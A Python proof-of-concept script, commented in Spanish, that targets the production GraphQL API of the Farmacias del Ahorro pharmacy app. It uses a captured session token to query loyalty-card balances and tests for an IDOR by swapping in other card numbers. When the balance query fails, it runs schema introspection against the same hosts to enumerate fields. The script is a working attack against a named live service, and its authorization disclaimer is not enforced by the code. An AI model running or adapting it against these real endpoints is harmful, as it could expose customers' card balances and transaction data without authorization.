#!/usr/bin/env python3
"""
PoC - consulta de saldo del Monedero del Ahorro (Farmacias del Ahorro app)

Reconstruido por analisis estatico de libapp.so (binario Dart/Flutter) de la
version 9.14.2 de la app. Uso previsto: pruebas de seguridad AUTORIZADAS sobre
cuentas/tarjetas propias o de prueba. NO usar contra tarjetas de terceros sin
autorizacion explicita - eso seria acceso no autorizado a datos financieros.

Antes de correrlo:
  1. Reemplaza BEARER_TOKEN con un token de sesion real (capturado de tu propia
     sesion logueada en la app, ej. con HTTP Toolkit/Burp/mitmproxy).
  2. Reemplaza CARD_NUMBER con el numero de tu propia tarjeta Monedero del
     Ahorro (para la prueba "control": deberia regresar tu propio saldo).
  3. Para probar el IDOR, corre el script una segunda vez cambiando SOLO
     CARD_NUMBER por el de otra tarjeta de PRUEBA (no de un tercero real) y
     compara si el backend devuelve datos igual, o si rechaza la peticion.

Este script prueba automaticamente los DOS hosts "AppServer" encontrados en
el binario (prod y el que parece ser staging/default), y si getBalanceCard
falla en alguno, dispara una query de introspeccion contra ese mismo host
para listar los campos reales de Mutation y Query - asi se confirma si el
campo se renombro/removio en vez de seguir adivinando.

pip install requests
"""

import json
import requests

HOSTS = [
    "https://fdafastapiprod.omni.pro/graphql",  # marcado como prod en el binario
    "https://fdafastapi.omni.pro/graphql",      # aparece mas veces, posible staging/default
]

BEARER_TOKEN = "PON_AQUI_TU_TOKEN_DE_SESION"
CARD_NUMBER = "PON_AQUI_EL_NUMERO_DE_TARJETA_A_PROBAR"

BALANCE_QUERY_TEMPLATE = (
    "mutation {{\n"
    "    getBalanceCard(input:\n"
    "     {{\n"
    "        card:\"{card}\"\n"
    "        }}\n"
    "    )\n"
    "    {{\n"
    "        transaction_id\n"
    "        card\n"
    "        card_balance\n"
    "        card_balance_detail1\n"
    "        card_balance_detail2\n"
    "        operation_date\n"
    "        error_id\n"
    "        message\n"
    "    }}\n"
    "}}"
)

INTROSPECTION_QUERY = """
query {
  __schema {
    mutationType {
      fields {
        name
        args { name }
      }
    }
    queryType {
      fields {
        name
        args { name }
      }
    }
  }
}
"""


def post_graphql(url: str, query: str, token: str) -> requests.Response:
    headers = {
        "Content-Type": "application/json; charset=UTF-8",
        "Authorization": f"Bearer {token}",
    }
    body = {"query": query}
    resp = requests.post(url, headers=headers, json=body, timeout=15)
    return resp


def intentar_balance(url: str, card_number: str, token: str):
    query = BALANCE_QUERY_TEMPLATE.format(card=card_number)
    print(f"\n=== POST {url} (getBalanceCard) ===")
    print("Body:", json.dumps({"query": query}, indent=2, ensure_ascii=False))
    r = post_graphql(url, query, token)
    print("Status:", r.status_code)
    try:
        data = r.json()
        print(json.dumps(data, indent=2, ensure_ascii=False))
    except ValueError:
        print(r.text)
        return False
    return "errors" not in data or data.get("data") is not None


def intentar_introspeccion(url: str, token: str):
    print(f"\n=== POST {url} (introspeccion: campos reales de Mutation/Query) ===")
    r = post_graphql(url, INTROSPECTION_QUERY, token)
    print("Status:", r.status_code)
    try:
        data = r.json()
    except ValueError:
        print(r.text)
        return

    if "errors" in data and not data.get("data"):
        print("Introspeccion bloqueada o fallo:", json.dumps(data["errors"], indent=2, ensure_ascii=False))
        return

    schema = data.get("data", {}).get("__schema", {})
    for root_name in ("mutationType", "queryType"):
        root = schema.get(root_name)
        if not root:
            continue
        fields = root.get("fields", [])
        print(f"\n-- Campos de {root_name} ({len(fields)}) --")
        for f in fields:
            args = ", ".join(a["name"] for a in f.get("args", []))
            # Resalta cualquier campo que suene a balance/monedero/card para
            # ubicar el nombre real si getBalanceCard cambio.
            marker = " <<<" if any(
                kw in f["name"].lower() for kw in ("balance", "monedero", "card")
            ) else ""
            print(f"  {f['name']}({args}){marker}")


if __name__ == "__main__":
    for host in HOSTS:
        ok = intentar_balance(host, CARD_NUMBER, BEARER_TOKEN)
        if not ok:
            # Si getBalanceCard fallo en este host, intenta ver el esquema real
            intentar_introspeccion(host, BEARER_TOKEN)
